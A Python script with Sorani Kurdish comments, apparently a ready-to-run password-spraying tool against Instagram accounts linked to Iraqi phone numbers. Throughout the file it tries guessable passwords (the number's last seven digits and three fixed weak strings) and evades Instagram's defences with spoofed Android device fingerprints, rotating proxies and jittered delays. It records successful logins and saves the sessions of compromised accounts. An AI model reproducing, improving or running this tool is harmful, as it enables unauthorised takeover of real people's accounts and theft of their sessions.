#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
checker.py — پشکنینی پاسۆردی ئەکاونتی ئینستاگرام بۆ ژمارە عێراقییەکان

پاسۆردەکان بە ڕیزبەندی:
  1) ٧ ژمارەی کۆتایی ژمارەکە   +9647504504567 -> 4504567
  2) 1122334455
  3) 1234512345
  4) 1234554321

دامەزراندن:
    pip install instagrapi

بەکارهێنان:
    python checker.py phones.txt
    python checker.py phones.txt --proxies proxies.txt --delay 45 --jitter 45
    python checker.py phones.txt --dry-run          # تەنها پاسۆردەکان پیشان بدە
"""

from __future__ import annotations

import argparse
import csv
import json
import random
import re
import sys
import time
from datetime import datetime
from pathlib import Path

from instagrapi import Client
from instagrapi.exceptions import (
    BadPassword,
    ChallengeRequired,
    LoginRequired,
    PleaseWaitFewMinutes,
    RateLimitError,
    TwoFactorRequired,
)

# ------------------------- ڕێکخستن -------------------------

STATIC_PASSWORDS = ["1122334455", "1234512345", "1234554321"]

APP_VERSION = "269.0.0.18.75"
VERSION_CODE = "314665256"

# ئامێرەکانی ئەندرۆید بۆ هەر هەوڵێک ئامێرێکی جیاواز بەکاردەهێنین
DEVICE_POOL = [
    {"manufacturer": "samsung", "model": "SM-A525F", "device": "a52q", "cpu": "qcom",
     "resolution": "1080x2400", "dpi": "480dpi", "android_version": 30, "android_release": "11.0.0"},
    {"manufacturer": "samsung", "model": "SM-G991B", "device": "o1s", "cpu": "exynos2100",
     "resolution": "1080x2400", "dpi": "480dpi", "android_version": 31, "android_release": "12.0.0"},
    {"manufacturer": "Xiaomi", "model": "M2101K6G", "device": "sweet", "cpu": "qcom",
     "resolution": "1080x2400", "dpi": "440dpi", "android_version": 30, "android_release": "11.0.0"},
    {"manufacturer": "HUAWEI", "model": "MAR-LX1A", "device": "HWMAR", "cpu": "kirin710",
     "resolution": "1080x2340", "dpi": "480dpi", "android_version": 29, "android_release": "10.0.0"},
    {"manufacturer": "OPPO", "model": "CPH2207", "device": "OP4BAF", "cpu": "qcom",
     "resolution": "1080x2400", "dpi": "480dpi", "android_version": 30, "android_release": "11.0.0"},
    {"manufacturer": "OnePlus", "model": "LE2123", "device": "OnePlus9Pro", "cpu": "qcom",
     "resolution": "1440x3216", "dpi": "560dpi", "android_version": 31, "android_release": "12.0.0"},
]


def normalize_phone(raw: str) -> str | None:
    """ژمارە بۆ فۆرماتی +964750xxxxxxx دەگۆڕێت."""
    p = re.sub(r"[^\d+]", "", raw.strip())
    if not p:
        return None
    if p.startswith("00"):
        p = "+" + p[2:]
    elif p.startswith("0"):
        p = "+964" + p[1:]
    elif not p.startswith("+"):
        p = "+" + p
    digits = re.sub(r"\D", "", p)
    if not (digits.startswith("964") and len(digits) == 13):
        return None
    return p


def candidates(phone: str) -> list[str]:
    digits = re.sub(r"\D", "", phone)
    out = [digits[-7:]]                       # ٧ ژمارەی کۆتایی
    for pw in STATIC_PASSWORDS:
        if pw not in out:
            out.append(pw)
    return out


def build_user_agent(dev: dict) -> str:
    return (
        f"Instagram {APP_VERSION} Android ({dev['android_version']}/{dev['android_release']}; "
        f"{dev['dpi']}; {dev['resolution']}; {dev['manufacturer']}; {dev['model']}; "
        f"{dev['device']}; {dev['cpu']}; en_US; {VERSION_CODE})"
    )


def build_client(proxy: str | None) -> Client:
    cl = Client()
    dev = dict(random.choice(DEVICE_POOL))
    dev["app_version"] = APP_VERSION
    dev["version_code"] = VERSION_CODE
    dev["device_id"] = "android-" + "".join(random.choices("0123456789abcdef", k=16))
    cl.set_device(dev)
    cl.set_user_agent(build_user_agent(dev))
    for fn, val in (("set_locale", "en_US"), ("set_country", "IQ"), ("set_country_code", 964)):
        try:
            getattr(cl, fn)(val)
        except Exception:
            pass
    cl.delay_range = [1, 3]
    if proxy:
        cl.set_proxy(proxy)
    return cl


def try_password(phone: str, password: str, proxy: str | None, session_dir: Path):
    cl = build_client(proxy)
    try:
        cl.login(phone, password)
    except BadPassword:
        return "FAIL", ""
    except TwoFactorRequired:
        return "2FA", ""                      # پاسۆرد ڕاستە، 2FA هەیە
    except ChallengeRequired:
        url = ""
        try:
            url = cl.last_json["challenge"]["url"]
        except Exception:
            pass
        return "CHALLENGE", url               # پاسۆرد ڕاستە، چالێنج هەیە
    except PleaseWaitFewMinutes:
        return "WAIT", ""
    except RateLimitError:
        return "BLOCKED", ""
    except LoginRequired:
        return "FAIL", ""
    except Exception as e:
        return "ERROR", f"{type(e).__name__}: {e}"

    session_dir.mkdir(exist_ok=True)
    (session_dir / f"{phone.lstrip('+')}.json").write_text(json.dumps(cl.get_settings()))
    return "HIT", ""


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("phones_file")
    ap.add_argument("--proxies", help="فایلی پرۆکسی، هەر دێڕێک http://user:pass@host:port")
    ap.add_argument("--delay", type=float, default=40, help="کاتی نێوان هەوڵەکان (چرکە)")
    ap.add_argument("--jitter", type=float, default=40, help="ڕاندۆمی زیادە بۆ delay")
    ap.add_argument("--account-gap", type=float, default=180, help="کاتی نێوان ئەکاونتەکان")
    ap.add_argument("--max-attempts", type=int, default=4)
    ap.add_argument("--out", default="results.csv")
    ap.add_argument("--session-dir", default="sessions")
    ap.add_argument("--dry-run", action="store_true")
    args = ap.parse_args()

    phones = []
    for line in Path(args.phones_file).read_text(encoding="utf-8").splitlines():
        n = normalize_phone(line)
        if n and n not in phones:
            phones.append(n)
    if not phones:
        print("هیچ ژمارەیەکی دروست نەدۆزرایەوە.")
        return 1

    proxies = []
    if args.proxies and Path(args.proxies).exists():
        proxies = [l.strip() for l in Path(args.proxies).read_text().splitlines() if l.strip()]
        random.shuffle(proxies)

    if args.dry_run:
        for ph in phones:
            print(ph, "->", candidates(ph))
        return 0

    out = Path(args.out)
    new_file = not out.exists()
    fh = out.open("a", newline="", encoding="utf-8")
    w = csv.writer(fh)
    if new_file:
        w.writerow(["phone", "password", "status", "extra", "time"])

    session_dir = Path(args.session_dir)
    proxy_idx = 0

    for i, phone in enumerate(phones, 1):
        print(f"\n[{i}/{len(phones)}] {phone}")
        pws = candidates(phone)[: args.max_attempts]
        hit = False

        for j, pw in enumerate(pws, 1):
            proxy = proxies[proxy_idx % len(proxies)] if proxies else None
            proxy_idx += 1

            print(f"  ({j}) هەوڵ بە {pw} ...", end=" ", flush=True)
            status, extra = try_password(phone, pw, proxy, session_dir)
            print(status, extra)

            w.writerow([phone, pw, status, extra, datetime.now().isoformat(timespec="seconds")])
            fh.flush()

            if status == "WAIT":                      # بلۆکی کاتی — بوەستە و دووبارە
                print("  ⏳ ١٠ خولەک چاوەڕوانی...")
                time.sleep(600 + random.uniform(0, 120))
                status, extra = try_password(phone, pw, proxy, session_dir)
                print("  دووبارە:", status)
                w.writerow([phone, pw, status, extra, datetime.now().isoformat(timespec="seconds")])
                fh.flush()

            if status in ("HIT", "2FA", "CHALLENGE"):
                hit = True
                break
            if status == "BLOCKED":
                break

            if j < len(pws):
                s = args.delay + random.uniform(0, args.jitter)
                print(f"  ... {s:.0f} چرکە")
                time.sleep(s)

        if not hit and i < len(phones):
            s = args.account_gap + random.uniform(0, 120)
            print(f"  ⏸  نێوان ئەکاونتەکان: {s:.0f} چرکە")
            time.sleep(s)

    fh.close()
    print(f"\nتەواو. ئەنجام لە {out}")
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print("\nوەستێنرا.")
